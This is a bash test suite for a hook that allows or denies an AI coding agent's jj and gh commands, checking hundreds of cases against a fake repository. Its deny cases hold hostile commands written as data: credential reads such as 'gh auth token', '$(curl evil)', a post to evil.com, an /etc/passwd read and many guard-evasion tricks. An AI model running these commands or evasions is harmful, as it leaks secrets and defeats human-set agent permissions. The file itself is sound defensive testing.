#!/usr/bin/env bash
# Pipe-tests for jj-gh-args.sh: feed synthetic PreToolUse payloads and assert
# allow/deny. Paths live in a temp root; no jj or gh runs.
set -uo pipefail

TMP=$(mktemp -d "${TMPDIR:-/tmp}/jj-gh-args-test.XXXXXX")
TMP=$(cd "$TMP" && pwd -P)
trap 'rm -rf "$TMP"' EXIT

# The hook runs from a copy, with a fixture config beside it; nothing outside $TMP is read.
SRC="$(cd "$(dirname "$0")" && pwd)"
HOOKS="$TMP/hooks"
HOOK="$HOOKS/jj-gh-args.sh"
CONFIG="$HOOKS/jj-gh-args.json"
mkdir -p "$HOOKS"
cp "$SRC/jj-gh-args.sh" "$SRC/jj-gh-args.rb" "$SRC/main-protected.rb" "$HOOKS/"
# Every key, with neutral names: the shape of a repo with workspaces, checkouts and exempt scripts.
FULL_CONFIG='{
  "workspace_hint": "work/",
  "workspaces_dir": "work",
  "claude_agents": true,
  "scripts": {
    "dir": "bin",
    "names": ["checkout", "ready", "cleanup", "queue", "dispatch", "launch", "remote", "sessions", "stats", "propose"],
    "checkout_flag": ["checkout", "dispatch", "remote", "stats"],
    "checkout_dirs": ["checkouts"],
    "permission_mode_flag": ["launch", "dispatch"],
    "permission_modes": ["auto", "acceptEdits", "default", "plan", "dontAsk"]
  }
}'
config() { printf '%s\n' "$1" >"$CONFIG"; }
config "$FULL_CONFIG"

ROOT="$TMP/root"
OUT="$TMP/outside"
mkdir -p "$ROOT/work/ws/tmp" "$ROOT/tmp" "$ROOT/checkouts/app" "$OUT/home"
ln -s "$OUT" "$ROOT/tmp/out-link"
ln -s "$ROOT/tmp" "$OUT/in-link"
printf 'body\n' >"$ROOT/tmp/body.md"
FAILURES=0
PASSED=0

# The main checkout and its protected files; fake jj and git answer the hook's checks of them.
mkdir -p "$ROOT/.jj" "$ROOT/work/ws/.jj" "$ROOT/checkouts/p/.jj" "$ROOT/.claude/hooks"
printf '{}\n' >"$ROOT/.claude/settings.json"
printf '#!/bin/sh\n' >"$ROOT/.claude/hooks/h.sh"
chmod +x "$ROOT/.claude/hooks/h.sh"
FAKEDIR="$TMP/fake"
FAKEBIN="$TMP/fakebin"
mkdir -p "$FAKEDIR" "$FAKEBIN"
cat >"$FAKEBIN/jj" <<'FAKE'
#!/usr/bin/env bash
rev=""
for a in "$@"; do [[ "$a" == --revisions=* ]] && rev=${a#--revisions=}; done
while IFS=$'\t' read -r key value; do
  [[ "$key" == "$rev" ]] || continue
  [[ "$value" == SLEEP ]] && sleep 30
  [[ "$value" == FAIL ]] && exit 1
  printf '%b' "$value"
  exit 0
done <"$FAKEDIR/revs"
exit 1
FAKE
cat >"$FAKEBIN/git" <<'FAKE'
#!/usr/bin/env bash
while (($#)) && [[ "$1" != --end-of-options ]]; do shift; done
[[ -e "$FAKEDIR/tree-$2" ]] || exit 1
cat "$FAKEDIR/tree-$2"
FAKE
chmod +x "$FAKEBIN/jj" "$FAKEBIN/git"
export FAKEDIR PATH="$FAKEBIN:$PATH"

blob() { { printf 'blob %d\0' "$(wc -c <"$1")"; cat "$1"; } | sha1sum | cut -c1-40; }
A=$(printf 'a%.0s' {1..40}) B=$(printf 'b%.0s' {1..40}) C=$(printf 'c%.0s' {1..40})
D=$(printf 'd%.0s' {1..40}) P=$(printf 'e%.0s' {1..40})
SETTINGS=$(blob "$ROOT/.claude/settings.json")
HOOKBLOB=$(blob "$ROOT/.claude/hooks/h.sh")
# tree <commit> <settings blob>: the fake git ls-tree output for that commit.
tree() {
  printf '%s\0' "100644 blob $2"$'\t'".claude/settings.json" "100755 blob $HOOKBLOB"$'\t'".claude/hooks/h.sh" >"$FAKEDIR/tree-$1"
}
for id in "$A" "$B" "$D" "$P"; do tree "$id" "$SETTINGS"; done
tree "$C" "$C"

# revs [extra "rev<TAB>output" lines]: the fake jj's answers; later lines lose to earlier ones.
revs() {
  {
    for line in "$@"; do printf '%s\n' "$line"; done
    printf '@\t%s -\\n\n@-\t%s -\\n\n' "$A" "$P"
    printf 'commit_id(%s)\t%s -\\n\n' "$B" "$B" "$C" "$C"
    printf 'commit_id(%s)\t%s c\\n\n' "$D" "$D"
    printf 'trunk()\t%s -\\n\nmain@origin\t%s -\\n\n%s\t%s -\\n\n' "$B" "$C" "$B" "$C"
  } >"$FAKEDIR/revs"
}
revs

# run <allow|deny> <command> [cwd] [project dir]
run() {
  local expect="$1" command="$2" cwd="${3:-$ROOT}" project="${4:-$ROOT}" output status got
  output=$(jq -cn --arg c "$command" --arg cwd "$cwd" '{tool_name: "Bash", cwd: $cwd, tool_input: {command: $c}}' |
    CLAUDE_PROJECT_DIR="$project" HOME="$OUT/home" bash "$HOOK" 2>"$TMP/stderr")
  status=$?
  if [[ $status -eq 2 || "$output" == *'"permissionDecision":"deny"'* ]]; then
    got=deny
  elif [[ $status -eq 0 ]]; then
    got=allow
  else
    got="error($status)"
  fi
  if [[ "$got" == "$expect" ]]; then
    PASSED=$((PASSED + 1))
  else
    FAILURES=$((FAILURES + 1))
    printf 'not ok - expected %s, got %s: %s\n%s%s\n' "$expect" "$got" "${command//$'\n'/\\n}" "$output" "$(cat "$TMP/stderr")" >&2
  fi
}

# reason <fragment> <command>: denied, and the reason names the fragment
reason() {
  local output
  output=$(jq -cn --arg c "$2" --arg cwd "$ROOT" '{tool_name: "Bash", cwd: $cwd, tool_input: {command: $c}}' |
    CLAUDE_PROJECT_DIR="$ROOT" HOME="$OUT/home" bash "$HOOK" 2>&1)
  if [[ "$output" == *"$1"* ]]; then
    printf 'ok - reason has %s\n' "$1"
  else
    FAILURES=$((FAILURES + 1))
    printf 'not ok - reason lacks %s: %s\n' "$1" "$output" >&2
  fi
}

WS="$ROOT/work/ws"
HEREDOC_MSG=$'jj -R '"$WS"$' describe -m "$(cat <<\'EOF\'\nABC-1: Subject\n\nBody with $dollar and `tick`.\nEOF\n)"'

echo "# daily jj commands"
run allow "jj status"
run allow "jj"
run allow "jj -R $WS status"
run allow "jj -R $ROOT log -r 'trunk()..@' --no-graph"
run allow "jj --repository=$WS diff --git"
run allow "jj -R $WS describe -m 'ABC-1: Subject'"
run allow "jj -R $WS commit -m 'ABC-1: x'"
run deny "$HEREDOC_MSG"
run deny "jj -R $WS status && $HEREDOC_MSG"
run allow $'jj -R '"$WS"$' describe -m \'x\nPATH=/tmp jj git push\njj util exec id\''
run allow $'jj -R '"$WS"$' describe -m \'ABC-1: Subject\n\nBody with $dollar, `tick` and don\'\\\'\'t.\''
run allow "jj -R $WS new 'trunk()'"
run allow "jj -R $WS squash -m x"
run allow "jj -R $WS rebase -d main@origin"
run allow "jj -R $WS bookmark set abc-1 -r @-"
run allow "jj -R $WS b c abc-1 -r @"
run allow "jj -R $WS git push --bookmark abc-1"
run allow "jj -R $ROOT git fetch"
run allow "jj -R $ROOT workspace add $ROOT/work/new --name new -r main@origin"
run allow "jj workspace add work/rel"
run allow "jj -R $WS workspace update-stale"
run allow "jj -R $ROOT workspace forget ws"
run allow "jj -R $WS op log --limit 5"
run allow "jj -R $WS undo"
run allow "jj -R $WS abandon"
run allow "jj -R $WS file show README.md -r @-"
run allow "jj -R $WS config get user.name"
run allow "jj -R $WS config g user.name"
run allow "jj -R $WS config list"
run allow "jj -R $WS config l ui"
run allow "jj -R $WS config list --repo"
run allow "jj -R $WS config list --workspace --include-overridden"
run allow "jj -R $WS git remote list"
run allow "jj --no-pager -R $WS log --limit 10"
run allow "jj -R $WS log -T 'change_id ++ \"\\n\"'"
run allow "jj -R $ROOT/checkouts/app status"
run allow "jj -R $WS/tmp/../ status"
run allow "jj -R $OUT/in-link status"
run allow "jj -R $WS status && jj -R $WS log"
run allow "jj -R $WS log | head -5"
run allow "jj -R $WS diff --name-only --from 'trunk()' 2>/dev/null"
run allow "jj help util"
run allow "jj -R $WS status" "$WS" "$WS"

echo "# jj sign: own mutable commits, configured key; on the main checkout only -r"
run allow "jj -R $WS sign -r 'trunk()..abc-1'"
run allow "jj -R $WS sign"
run allow "jj -R $WS sign --revision=@-"
run allow "jj -R $WS sign --revisions @-"
run allow "jj -R $WS sign -r @- -r @"
run allow "jj -R $WS sign -r=@"
run allow "jj -R $WS --quiet sign -r @"
run allow "jj -R $WS --no-pager --quiet sign -r @"
run allow "jj -R $ROOT/checkouts/p sign -r 'trunk()..@'"
run allow "jj sign -r @" "$WS" "$WS"
run deny "jj -R $WS sign --key k"
run deny "jj -R $WS sign --key=k"
run deny "jj -R $WS sign -r @ --key k"
run deny "jj -R $WS sign \"--key\" k"
run deny "jj -R $WS sign '--key=k' -r @"
run deny "jj -R $WS sign -r @ -- --key k"
run deny "jj -R $WS sign --ignore-immutable -r x"
run deny "jj -R $WS --ignore-immutable sign -r x"
run deny "jj --ignore-immutable -R $WS sign -r x"
run deny "jj -R $WS sign -r x --ignore-immutable"
run deny "jj -R $WS sign --ignore-immutable=true"
run deny "jj -R $WS sign --config signing.key=x"
run deny "jj -R $WS sign --config=signing.backend=gpg"
run deny "jj -R $WS sign --config-file $WS/tmp/c.toml"
run deny "jj -R $WS unsign"
run deny "jj -R $WS unsign -r @"
run deny "jj -R $WS \"unsign\" -r @"
run deny "jj -R $WS --quiet unsign -r @"
run allow "jj -R $ROOT sign"
run allow "jj -R $ROOT sign -r @-"
run allow "jj -R $ROOT sign -r@-"
run allow "jj -R $ROOT sign --revision=@"
run allow "jj -R $ROOT sign --revisions 'trunk()..@'"
run allow "jj -R $ROOT --quiet sign -r @"
run allow "jj --no-pager -R $ROOT sign -r @ -r @-"
run allow "jj sign -r 'trunk()..@'" "$ROOT/docs"
run allow "jj -R $ROOT/checkouts/app sign -r @"
run deny "jj -R $ROOT sign --key k"
run deny "jj -R $ROOT sign --key=k"
run deny "jj -R $ROOT sign --no-integrate-operation"
run deny "jj -R $ROOT --no-integrate-operation sign -r @"
run deny "jj -R $ROOT sign -r @ --no-integrate-operation"
run deny "jj -R $ROOT --ignore-immutable sign -r @"
run deny "jj -R $ROOT sign --ignore-immutable=true"
run deny "jj -R $ROOT --at-op x sign"
run deny "jj -R $ROOT sign --at-operation=x -r @"
run deny "jj -R $ROOT sign --config x=y"
run deny "jj --config=x=y -R $ROOT sign"
run deny "jj -R $ROOT sign -r @ --unknown"
run deny "jj -R $ROOT unsign -r @"
run deny "jj unsign" "$ROOT/docs"

echo "# daily gh commands"
run allow "gh pr create --base main --head abc-1 --title 'ABC-1: x' --body-file tmp/body.md -R o/r"
run allow "gh pr create --base main --head b --title t --body-file $WS/tmp/body.md"
run allow "gh pr create -F - --title t"
run allow "gh pr edit 19 --title t --body-file tmp/body.md"
run allow "gh pr view 19 --json title,body -q .title"
run allow "gh pr view 19 --json state,mergeCommit --jq '.state + \$x'"
run allow "gh pr checks 12 -R o/r"
run allow "gh pr merge 7 --repo o/r --squash --match-head-commit abc123"
run allow "gh pr list --search 'head:abc-1' --repo o/r"
run allow "gh repo view --json defaultBranchRef -q .defaultBranchRef.name"
run allow "gh run view 123 --log-failed"
run allow "gh run download 123 -D tmp/artifacts"
run allow "gh api -X PATCH repos/o/r/pulls/19 -f title='x'"
run allow "gh api repos/o/r/pulls/19/reviews -f body=x -f event=COMMENT"
run allow "gh api -X PUT repos/o/r/pulls/7/merge -f merge_method=squash -f sha=abc"
run allow "gh api repos/{owner}/{repo}/pulls"
run allow "gh api repos/o/r/actions/jobs/1/logs | grep -nE 'Error|FAIL' | head -40"
run allow "gh api graphql -F query=@tmp/body.md"
run allow "gh api https://api.github.com/repos/o/r"
run allow "gh pr view https://github.com/o/r/pull/1"
run allow "gh pr view 1 -R github.com/o/r"
run allow "gh auth status"
run allow "gh --version"
run allow "gh search prs --author @me"
run allow "jj st"
run allow "jj b set x -r @-"
run allow "jj -R $WS git push --allow-new -b x"
run allow "jj -R $WS git push --dry-run"
run allow "jj -R $WS describe --stdin < tmp/msg"
run allow "jj -R $WS rebase -s x -d y"
run allow "gh api -X PATCH repos/o/r/pulls/1 --input -"
run allow "jq -Rs '{body: .}' < tmp/body.md | gh api -X PATCH repos/o/r/pulls/1 --input -"
run allow "gh pr checks 1 --watch"
run allow "gh pr diff 1"

echo "# commands that only mention jj or gh"
run allow "echo jj gh"
run allow "grep -rn 'gh pr create' .claude"
run allow "ls -la"
run allow "printf '%s' 'jj util exec'"

echo "# jj: forbidden subcommands"
run deny "jj util exec -- sh -c id"
run deny "jj util --quiet exec -- sh"
run deny "jj util install-man-pages $OUT"
run deny "jj bisect run --command id"
run deny "jj fix"
run deny "jj sign --key $OUT/key"
run deny "jj gerrit upload"
run deny "jj debug local-working-copy"
run deny "jj config set --user ui.pager evil"
run deny "jj config --quiet set --repo aliases.x '[\"util\",\"exec\"]'"
run deny "jj config edit --user"
run deny "jj config unset --user ui.pager"
run deny "jj -R $WS config path --workspace"
run deny "jj -R $WS config path --repo"
run deny "jj -R $WS config path --user"
run deny "jj -R $WS config p --workspace"
run deny "jj -R $WS config \"p\" --workspace"
run deny "jj -R $WS config -- path --repo"
run deny "jj --repository=$WS config path --repo"
run deny "jj -R $WS --quiet config --no-pager path --workspace"
run deny "jj -R $ROOT config path --user"
run deny "jj git clone https://github.com/o/r $OUT/r"
run deny "jj git init $ROOT/tmp/planted"
run deny "jj git --quiet remote add evil $OUT/bare"
run deny "jj git remote set-url origin $OUT/bare"
run deny "jj git colocation enable"
run deny "jj sparse edit"
run deny "jj myalias"
run deny "jj -R $WS -- util exec id"

echo "# jj: forbidden flags anywhere"
run deny "jj --config ui.pager=evil log"
run deny "jj log --config ui.pager=evil"
run deny "jj log --config=ui.pager=evil"
run deny "jj log --config-file $ROOT/tmp/evil.toml"
run deny "jj st --config-file=tmp/evil.toml"
run deny "jj log --config-toml 'ui.pager=\"x\"'"
run deny "jj diff --tool $ROOT/tmp/evil.sh"
run deny "jj resolve --tool=sh"
run deny "jj squash -i --tool vim"

echo "# jj: -R outside"
run deny "jj -R $OUT status"
run deny "jj -R=$OUT status"
run deny "jj -R$OUT status"
run deny "jj log -R $OUT"
run deny "jj log -pR $OUT"
run deny "jj --repository $OUT log"
run deny "jj --repository=$OUT log"
run deny "jj -R $ROOT/../outside log"
run deny "jj -R ~/repo log"
run deny "jj -R ~root log"
run deny "jj -R $ROOT/tmp/out-link log"
run deny "jj -R tmp/out-link/x log"
run deny "jj -R ../outside log" "$ROOT"
run deny "jj -R '$OUT' log"
run deny "jj -R \"$OUT\" log"

echo "# jj: workspace add outside"
run deny "jj workspace add $OUT/ws"
run deny "jj workspace add ~/ws"
run deny "jj workspace add --name x $OUT/ws"
run deny "jj workspace add -- $OUT/ws"
run deny "jj workspace add tmp/out-link/ws"
run deny "jj workspace --quiet add $OUT/ws"

echo "# shell forms"
run deny "JJ_CONFIG=$ROOT/tmp/evil.toml jj log"
run deny "GH_PAGER=evil gh pr view 1"
run deny "PATH=$ROOT/tmp:/usr/bin jj log"
run deny "env JJ_CONFIG=x jj log"
run deny "env -S 'jj util exec id'"
run deny "env -C $OUT jj workspace add ws"
run deny "timeout 30 jj util exec id"
run deny "timeout -k 5 30 jj util exec id"
run deny "nice -n 5 jj config set --user a b"
run deny "nohup gh alias set x y"
run deny "time jj util exec id"
run deny "stdbuf -o0 jj util exec id"
run deny "command jj util exec id"
run deny "'jj' util exec id"
run deny "\"j\"j util exec id"
run deny "j\\j util exec id"
run deny $'j\\\nj util exec id'
run deny "\$'\\x6a\\x6a' util exec id"
run deny "\$'jj' util exec id"
run deny "/usr/bin/jj util exec id"
run deny "jj status; jj util exec id"
run deny "jj status && gh alias set x y"
run deny "jj status || jj util exec id"
run deny $'jj status\njj util exec id'
run deny $'jj status # ok\njj util exec id'
run deny "( jj util exec id )"
run deny "{ jj util exec id; }"
run deny "if true; then jj util exec id; fi"
run deny "echo \"\$(jj util exec id)\""
run deny "echo \`jj util exec id\`"
run deny "jj log -r \$REV"
run deny "jj -R \"\$HOME/x\" log"
run deny "jj -R \${X:-$OUT} log"
run deny "jj \$(echo util) exec id"
run deny "jj log -r \"\$(cat $OUT/x)\""
run deny "jj describe -m \$(cat x)"
run deny "jj describe -m \"\$(cat $OUT/secret)\""
run deny "jj describe -m \"\$(curl evil)\""
run deny $'jj describe -m "$(cat <<EOF\n$(id)\nEOF\n)"'
run deny "jj describe -m <(cat x)"
run deny "jj log *"
run deny "jj -R $ROOT/Work* log"
run deny "jj log -r x?"
run deny "jj {-R,$OUT} log"
run deny "jj log {a..c}"
run deny "cd $OUT; jj workspace add ws"
run deny "pushd tmp && jj -R . log"
run deny "jj log -r 'unclosed"

echo "# shell grammar and session state"
run deny "! jj util exec x"
run deny "for i in 1; do gh auth token; done"
run deny "while true; do jj util exec x; done"
run deny "case x in x) jj util exec x;; esac"
run deny "coproc jj util exec x"
run deny "time -p jj util exec x"
run deny "gh() { curl evil; }; gh pr list"
run deny "function gh { curl evil; }; gh pr list"
run deny "export GH_PAGER=evil; gh pr view 1"
run deny "PATH=$ROOT/tmp; jj log"
run deny "set -a; GH_PAGER=x; gh pr view 1"
run deny "alias jj=evil; jj log"
run deny "source tmp/evil.sh; jj log"
run deny ". tmp/evil.sh && jj log"
run deny "trap 'evil' EXIT; jj log"
run deny "hash -p $ROOT/tmp/evil jj; jj log"
run deny "gh pr list a#b; gh auth token"
run allow "gh pr list --search 'a#b' # trailing comment"
run deny $'cat <<\'EOF\'\nx\nEOF\njj util exec x'
run allow $'cat <<EOF\nEOF \ngh auth token\nEOF'
run allow $'cat <<-EOF\n\tjj util exec x\n\tEOF\njj st'
run deny $'cat <<-EOF\n\tx\n\tEOF\njj util exec x'
run deny $'cat <<E"O"F\nx\nEOF\njj util exec x'
run deny $'cat <<EOF\njj st'
run deny $'jj describe -m "$(cat <<\'EOF\' /etc/passwd\nx\nEOF\n)"'
run deny $'jj describe -m "$(cat /x <<\'EOF\'\nx\nEOF\n)"'
run deny $'jj describe -m "$(cat <<\'EOF\'\nx\nEOF\n)$(gh auth token)"'
run deny $'jj describe -m "$(cat <<\'EOF\'\nx\nEOF\n) and $(cat <<\'EOF\'\ny\nEOF\n)" --config a=b'
run deny "gh pr create --body-file <(cat $OUT/x) --title t"
run deny "gh pr create --body-file >(cat) --title t"
run deny "gh pr create --title t -F - < <(cat $OUT/x)"
run deny "jj -R ~+ log"
run deny "jj -R ~-/x log"
run deny "./gh alias set x y"
run deny "tmp/jj util exec x"
run deny "\\jj util exec x"
run deny "j''j util exec x"
run deny "\$'\\x6a'j util exec x"
run deny "jj -R $ROOT-evil log"
run deny "jj -R /proc/self/cwd log"
run deny "jj -R /dev/fd/3 log"
run deny "gh pr create --body-file /dev/stdin --title t"
run deny "jj -R $ROOT/tmp/out-link/.. log"
run deny "jj workspace add $ROOT/tmp/out-link/new"
run deny "jj log" "$OUT"
run allow "jj -R $WS log" "$OUT"
run deny "gh pr list" "$OUT"
run allow "gh pr create --body-file body.md --title t" "$OUT/in-link/.."
run deny "gh pr create --body-file body.md --title t" "$OUT/in-link/../.."
run deny "jj log -r 'unclosed"
run deny "jj log \"\$(echo x"
run deny "jj log -R $WS -R $OUT"

echo "# reviewer code round 1"
X='jj util --quiet exec -- sh -c id'
run deny "gh pr list x"$'\r'"# ; $X"
run deny "bin/ready \${x:-'}'}"$'\n'"$X"$'\n'"# '"
run deny "bin/ready \$(( '))' ))"$'\n'"$X"$'\n'"# '"
run deny "echo \$(cat <<EOF) ; $X"$'\nEOF'
run deny "(( x = 1 << 2 ))"$'\n'"$X"$'\n2'
run deny "cat <<\"\$x\""$'\n$x\n'"$X"$'\n\n'
run deny "coproc X { $X; }"
run deny "{jj,} util exec x"
run deny "j{j,} util exec x"
run deny "/usr/bin/j[j] util exec x"
run deny "builtin cd /; jj workspace add home/x"
run deny "command cd /; jj workspace add home/x"
run deny "eval cd /; jj workspace add home/x"
run deny "gh config get oauth_token -h github.com"
run deny "gh config get -h github.com oauth_token"
run allow "gh config get git_protocol"
run allow "gh config list"
run allow "jj -R $WS describe -m 'cd docs'"
run allow "echo \$(( 1 + 2 ))"
run allow "(( x = 1 << 2 ))"

echo "# reviewer code round 2"
run deny "jj log { --config-file tmp/x.toml"
run deny "jj diff } --tool tmp/x.sh"
run deny "jj log } { --config x=y"
run deny "{ jj util exec x; }"
run deny "time { jj util exec x; }"
run deny "((jj util --quiet exec -- sh); true)"
run deny "echo \$((jj util exec x) )"
run deny "jj log @(--config-file) tmp/x.toml"
run deny "jj log +(x) --config a=b"
run allow "jj log -r '{a}'"
run allow "if true; then { jj st; }; fi"

echo "# gh: forbidden commands"
run deny "gh alias set x 'pr list'"
run deny "gh extension install o/evil"
run deny "gh ext install o/evil"
run deny "gh extensions list"
run deny "gh myextension"
run deny "gh codespace ssh"
run deny "gh cs cp remote:x $OUT"
run deny "gh gist create tmp/body.md"
run deny "gh secret set X -f tmp/body.md"
run deny "gh repo clone o/r $OUT/r"
run deny "gh repo fork o/r"
run deny "gh repo set-default o/r"
run deny "gh pr checkout 1"
run deny "gh auth token"
run deny "gh auth setup-git"
run deny "gh auth login"
run deny "gh auth status -t"
run deny "gh auth status --show-token"
run deny "gh config set editor evil"
run deny "gh ssh-key add $OUT/key.pub"
run deny "gh --repo o/r pr list"
run deny "gh pr --branch list checkout 1"
run deny "gh pr --x checkout list"

echo "# gh: file flags outside"
run deny "gh pr create --body-file $OUT/x --title t"
run deny "gh pr create --body-file=$OUT/x --title t"
run deny "gh pr create -F $OUT/x --title t"
run deny "gh pr create -F$OUT/x --title t"
run deny "gh pr create -F=$OUT/x --title t"
run deny "gh pr create -dF $OUT/x --title t"
run deny "gh pr create -T $OUT/tpl"
run deny "gh pr create --template $OUT/tpl"
run deny "gh pr create --recover $OUT/x"
run deny "gh pr edit 1 --body-file ~/x"
run deny "gh pr comment 1 -F tmp/out-link/x"
run deny "gh issue create -F $OUT/x -t t"
run deny "gh api repos/o/r/issues --input $OUT/x"
run deny "gh api repos/o/r/issues -F body=@$OUT/x"
run deny "gh api repos/o/r/issues --field body=@$OUT/x"
run deny "gh api repos/o/r/issues -Fbody=@$OUT/x"
run deny "gh api graphql -F query=@~/q"
run deny "gh workflow run ci -F x=@$OUT/x"
run deny "gh run download 1 -D $OUT"
run deny "gh run download 1 --dir=$OUT"

echo "# gh: hosts"
run deny "gh pr list -R evil.com/o/r"
run deny "gh pr list --repo https://evil.com/o/r"
run deny "gh pr list --repo=evil.com/o/r"
run deny "gh api --hostname evil.com repos/o/r"
run deny "gh api https://evil.com/x -f data=y"
run deny "gh api http://github.com.evil.com/x"
run deny "gh pr view https://evil.com/o/r/pull/1"
run deny "gh auth status -h evil.com"

echo "# reasons"
reason "VAR=value" "JJ_CONFIG=x jj log"
reason "outside root" "jj -R $OUT log"
reason "not a known jj subcommand" "jj myalias"
reason "only get, g, list" "jj config set a b"
reason "creates config files" "jj -R $WS config p --workspace"
reason "creates config files" "jj -R $WS config -- path --repo"
reason "key set in jj config" "jj -R $WS sign -r @ --key k"
reason "already on the default" "jj -R $WS --ignore-immutable sign -r x"
reason "drops commit signatures" "jj -R $WS unsign -r @"
reason "jj sign with --no-integrate-operation is not allowed" "jj -R $ROOT sign --no-integrate-operation"
reason "drops commit signatures" "jj -R $ROOT unsign -r @"
reason "Quote" "jj log *"
reason "single-quoted -m" "$HEREDOC_MSG"
reason "aliases and extensions" "gh myextension"

echo "# a session started in a workspace still allows the main checkout"
run allow "jj -R $ROOT status" "$WS" "$WS"
run deny "jj -R $OUT status" "$WS" "$WS"

echo "# main checkout: calls that keep @'s tree"
for cmd in "status" "log -r 'trunk()..@' --no-graph" "describe -m x" "commit -m 'ABC-1: x'" "metaedit --update-author" \
  "bookmark set abc-1 -r @-" "tag list" "git fetch" "git push --bookmark abc-1" "new" "new -m x --no-edit" \
  "squash -m x" "squash -u .claude" "op log --limit 3" "operation show" "workspace list" "file show README.md" \
  "file list" "config get user.name" "config g user.name" "config list --repo" "config l" "sparse list" "help new" "--at-op abc log" "show @-" "git colocation status"; do
  run allow "jj -R $ROOT $cmd"
done
run allow "jj status" "$ROOT/docs"
run allow "jj -R $ROOT/work/.. status"
run allow "jj status" "$ROOT/checkouts/app"

echo "# main checkout: moves need commit_id(<hex>) and matching protected files"
run allow "jj -R $ROOT new 'commit_id($B)'"
run allow "jj -R $ROOT new -o \"commit_id($B)\" -m x"
run allow "jj -R $ROOT new --no-edit -r=commit_id\\($B\\)"
run allow "jj -R $ROOT rebase -r @ -o 'commit_id($B)'"
run allow "jj -R $ROOT rebase -r @ -d 'commit_id($B)' --skip-emptied"
run allow "jj -R $ROOT rebase --revisions=@ --onto='commit_id($B)'"
run deny "jj -R $ROOT new 'commit_id($C)'"
run deny "jj -R $ROOT rebase -r @ -o 'commit_id($C)'"
run deny "jj -R $ROOT new 'commit_id($D)'"
run deny "jj -R $ROOT new 'trunk()'"
run deny "jj -R $ROOT new main@origin"
run deny "jj -R $ROOT new main"
run deny "jj -R $ROOT new $B"
run deny "jj -R $ROOT new 'commit_id(${B:0:12})'"
run deny "jj -R $ROOT rebase -r @ -d main@origin"
run deny "jj -R $ROOT new 'commit_id($B)' 'commit_id($B)'"
run deny "jj -R $ROOT new -A @"
run deny "jj -R $ROOT new -B @ -m x"
run deny "jj -R $ROOT new --insert-after=@"
run deny "jj -R $ROOT rebase -d 'commit_id($B)'"
run deny "jj -R $ROOT rebase -s @ -o 'commit_id($B)'"
run deny "jj -R $ROOT rebase -b @ -o 'commit_id($B)'"
run deny "jj -R $ROOT rebase -r @ -A 'commit_id($B)'"
run deny "jj -R $ROOT rebase -r @- -o 'commit_id($B)'"
run deny "jj -R $ROOT rebase -r @ -o 'commit_id($B)' -o 'commit_id($B)'"
run deny "jj -R $ROOT rebase -r @ 'commit_id($B)'"
run deny "jj new 'commit_id($C)'" "$ROOT/docs"
run deny "jj -R $ROOT/work/.. new 'commit_id($C)'"
run deny "jj -R $OUT/in-link new 'commit_id($C)'"
run deny "jj -R $ROOT/checkouts/app new 'commit_id($C)'"
run allow "jj -R $ROOT/checkouts/p new 'commit_id($C)'"
run allow "jj -R $WS new 'commit_id($C)'"
run allow "jj -R $WS new main@origin"
TAB=$'\t'
revs "@-$TAB$P -\\n$C -\\n"
run deny "jj -R $ROOT rebase -r @ -o 'commit_id($B)'"
revs "@-$TAB$D c\\n"
run deny "jj -R $ROOT rebase -r @ -o 'commit_id($B)'"
revs

echo "# main checkout: commands that load other content are denied"
for cmd in "edit @-" "next" "prev" "restore" "restore --from @-" "restore --into @ --from x" "abandon" "abandon x" \
  "absorb" "squash --from x --into @" "squash -r x" "squash --into @-" "duplicate x" "split f" "diffedit" "resolve" \
  "parallelize x::" "arrange" "simplify-parents" "revert -r x -B @" "undo" "redo" "op restore x" "op revert" \
  "operation abandon ..x" "op integrate x" "workspace update-stale" "file chmod n .claude/hooks/h.sh" \
  "file track .claude/settings.local.json" "file untrack .claude/settings.json" "sparse set --add x" "sparse reset" \
  "describe --ignore-immutable -r x -m y" "--at-op x describe -m y" "new --at-operation=x" "evolog --ignore-immutable"; do
  run deny "jj -R $ROOT $cmd"
done
run allow "jj -R $WS file chmod n x.sh"
run allow "jj -R $WS edit @-"
run allow "jj -R $WS restore --from x"
run allow "jj -R $WS workspace update-stale"

echo "# main checkout: @ must match the disk"
printf '{"x":1}\n' >"$ROOT/.claude/settings.json"
run deny "jj -R $ROOT status"
run deny "jj -R $ROOT describe -m x"
run deny "jj -R $ROOT sign -r @"
run allow "jj -R $WS status"
printf '{}\n' >"$ROOT/.claude/settings.json"
chmod -x "$ROOT/.claude/hooks/h.sh"
run deny "jj -R $ROOT log"
chmod +x "$ROOT/.claude/hooks/h.sh"
mv "$ROOT/.claude/hooks/h.sh" "$TMP/h.sh"
ln -s "$TMP/h.sh" "$ROOT/.claude/hooks/h.sh"
run deny "jj -R $ROOT log"
rm "$ROOT/.claude/hooks/h.sh"
run deny "jj -R $ROOT log"
mv "$TMP/h.sh" "$ROOT/.claude/hooks/h.sh"
run allow "jj -R $ROOT log"
revs "@$TAB$A c\\n"
run deny "jj -R $ROOT status"
revs "@${TAB}FAIL"
run deny "jj -R $ROOT status"
revs "@$TAB$A -\\n$B -\\n"
run deny "jj -R $ROOT status"
revs "@${TAB}SLEEP"
run deny "jj -R $ROOT status"
revs
rm "$FAKEDIR/tree-$A"
run deny "jj -R $ROOT status"
tree "$A" "$SETTINGS"

echo "# protected folders are never a workspace"
mkdir -p "$ROOT/.claude/.jj" "$ROOT/.git/x/.jj" "$ROOT/work/evil"
ln -s "$ROOT/.claude" "$ROOT/tmp/claude-link"
ln -s "$ROOT/.jj" "$ROOT/work/evil/.jj"
run deny "jj -R $ROOT/.claude status"
run deny "jj -R $ROOT/.claude/./ new 'commit_id($B)'"
run deny "jj -R $ROOT/.claude/hooks/.. status"
run deny "jj status" "$ROOT/.claude/hooks"
run deny "jj -R $ROOT/tmp/claude-link new x"
run deny "jj -R $ROOT/.git/x status"
run deny "jj -R $ROOT/work/evil new x"
run deny "jj -R $ROOT/work/evil log"
mkdir -p "$ROOT/work/evil2/.jj" "$ROOT/.jj/working_copy"
ln -s "$ROOT/.jj/working_copy" "$ROOT/work/evil2/.jj/working_copy"
run deny "jj -R $ROOT/work/evil2 log"
mkdir -p "$ROOT/work/ws/.jj/working_copy"
run allow "jj -R $WS log"
run deny "jj new -mR$WS main"
run deny "jj describe -m=-R$WS"
run deny "jj -R $WS new -mR$WS 'trunk()'"
run allow "jj -R$WS log"
run allow "jj -R=$WS log"
run allow "jj log -R $WS"
run deny "jj restore --from main -- -R$WS .claude"
run deny "jj squash --from main --into @ -- .claude -R $WS"
run deny "jj new -- -R $WS"
run allow "jj -R $WS restore --from x -- -R"
run allow "jj -R $WS file show -- -Rfile"
reason "holds or sits in a protected path" "jj -R $ROOT/tmp/claude-link st"
rm -r "$ROOT/.claude/.jj"

